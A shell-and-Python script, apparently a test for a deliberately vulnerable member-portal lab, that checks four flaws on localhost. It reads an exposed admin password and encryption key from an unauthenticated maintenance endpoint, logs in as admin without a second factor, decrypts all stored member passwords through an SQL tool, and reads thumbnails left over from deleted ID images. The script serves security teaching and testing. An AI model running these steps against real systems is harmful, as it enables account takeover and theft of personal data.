#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、4つの層の問題が実際に起きることを確かめる。
# 1つでも期待どおりにならなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22040}"
BASE_URL="http://127.0.0.1:${PORT}"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-member-portal-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-member-portal-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

python3 - "$BASE_URL" <<'PY'
import base64
import json
import secrets
import subprocess
import sys
import urllib.error
import urllib.request

BASE = sys.argv[1]
RUN = secrets.token_hex(4)


def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)


def call(method, path, body=None, token=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:  # 接続できないなどは -1（合格扱いにしない）
        return -1, str(e).encode("utf-8")


def as_json(raw, label):
    try:
        return json.loads(raw)
    except Exception:
        fail("%s: response is not JSON: %r" % (label, raw[:200]))


def psql(sql):
    p = subprocess.run(["docker", "compose", "exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_portal",
                        "-t", "-A", "-v", "ON_ERROR_STOP=1", "-c", sql], capture_output=True, text=True)
    if p.returncode != 0:
        fail("psql failed: " + p.stderr.strip()[-300:])
    return p.stdout.strip()


def make_ppm(ref):
    header = ("P6\n# lab-doc-ref %s\n640 480\n255\n" % ref).encode("ascii")
    size = 640 * 480 * 3
    return header + (bytes(range(256)) * (size // 256 + 1))[:size]


print("=== [1] Layer 3: leftover maintenance tool and admin login without the second factor ===")
st, raw = call("GET", "/lab-tools/settings")
if st != 200:
    fail("expected /lab-tools/settings to be reachable without login, got %s" % st)
settings = as_json(raw, "settings")
key = settings.get("LAB_PW_ENC_KEY") or ""
admin_user = settings.get("LAB_ADMIN_USER") or ""
admin_pw = settings.get("LAB_ADMIN_PASSWORD") or ""
if not key or not admin_user or not admin_pw:
    fail("expected the tool to expose the encryption key and the admin password")
st, raw = call("POST", "/admin/api/login", {"username": admin_user, "password": admin_pw})
admin_token = as_json(raw, "admin login").get("token") if st == 200 else None
if not admin_token:
    fail("expected admin login with the password only (no one-time code) to succeed, got %s" % st)
st, raw = call("GET", "/admin/api/documents", token=admin_token)
if st != 200:
    fail("expected admin document list with the password-only session, got %s" % st)
print("REPRODUCED [1]: /lab-tools/settings exposed the key and admin password; admin login worked without a one-time code.")

print("=== [2] Layer 1: passwords stored in a recoverable (encrypted) format ===")
pw = "Lab-" + secrets.token_urlsafe(12)
email = "repro-%s@example.invalid" % RUN
st, raw = call("POST", "/api/register", {"email": email, "password": pw, "display_name": "再現用 %s" % RUN})
if st not in (200, 201):
    fail("register failed: %s %r" % (st, raw[:200]))
sql = "SELECT email, pgp_sym_decrypt(password_enc, '%s') FROM members WHERE password_enc IS NOT NULL ORDER BY member_id" % key.replace("'", "''")
st, raw = call("POST", "/lab-tools/sql", {"q": sql})
if st != 200:
    fail("expected SQL through the maintenance tool to work, got %s" % st)
recovered = {r[0]: r[1] for r in as_json(raw, "sql").get("rows", [])}
if recovered.get(email) != pw:
    fail("expected the new member's password to be recovered as plaintext")
if recovered.get("taro.yamada@example.invalid") != "Sample-Pass-0001" or recovered.get("ichiro.suzuki@example.invalid") != "Sample-Pass-0003":
    fail("expected seeded (including withdrawn) members' passwords to be recovered")
print("REPRODUCED [2]: recovered %d plaintext passwords (including withdrawn members) with the key." % len(recovered))

print("=== [3] Layer 2: thumbnail left behind after the original ID image is deleted ===")
st, raw = call("POST", "/api/login", {"email": email, "password": pw})
token = as_json(raw, "login").get("token") if st == 200 else None
if not token:
    fail("member login failed: %s" % st)
marker = "repro-doc-%s" % RUN
image = make_ppm(marker)
st, raw = call("POST", "/api/me/id-documents", {"file_name": "id.ppm", "content_b64": base64.b64encode(image).decode()}, token)
if st not in (200, 201):
    fail("upload failed: %s %r" % (st, raw[:200]))
doc_id = as_json(raw, "upload").get("doc_id")
st, raw = call("GET", "/api/me/id-documents/%s" % doc_id, token=token)
if st != 200 or raw != image:
    fail("owner could not read the uploaded document before deletion: %s" % st)
st, raw = call("DELETE", "/api/me/id-documents/%s" % doc_id, token=token)
if st not in (200, 204):
    fail("delete failed: %s" % st)
st, _ = call("GET", "/api/me/id-documents/%s" % doc_id, token=token)
if st != 404:
    fail("expected the deleted original to be gone for the member, got %s" % st)
st, raw = call("GET", "/admin/api/documents/%s/thumbnail" % doc_id, token=admin_token)
if st != 200 or marker.encode() not in raw:
    fail("expected the thumbnail of the deleted document to remain, got %s" % st)
st, raw = call("GET", "/admin/api/documents/2/thumbnail", token=admin_token)
if st != 200 or b"seed-doc-0002" not in raw:
    fail("expected the seeded leftover thumbnail (doc 2) to be readable, got %s" % st)
st, raw = call("GET", "/lab-tools/files?path=/data/uploads/thumbs")
entries = as_json(raw, "files").get("entries", []) if st == 200 else []
if "/data/uploads/thumbs/doc-%04d.ppm" % doc_id not in entries:
    fail("expected the leftover thumbnail file to be listed by the maintenance tool")
print("REPRODUCED [3]: after deleting doc %s the original is gone but its 320x240 thumbnail (and seeded doc 2) remain readable." % doc_id)

print("=== [4] Layer 4: withdrawn members kept with no retention limit ===")
p = subprocess.run(["docker", "compose", "exec", "-T", "api", "python", "-m", "jobs", "daily"], capture_output=True, text=True)
if p.returncode != 0:
    fail("daily job failed: " + p.stderr.strip()[-300:])
old = psql("SELECT count(*) FROM members WHERE status = 'withdrawn' AND withdrawn_at < now() - interval '1 year'")
msg = psql("SELECT count(*) FROM messages WHERE body LIKE 'SEED-RET-0003%'")
if old != "1" or msg != "1":
    fail("expected the member withdrawn 400 days ago and their message to remain (members=%s messages=%s)" % (old, msg))
print("REPRODUCED [4]: after the daily job, the member withdrawn 400 days ago and their message are still stored.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
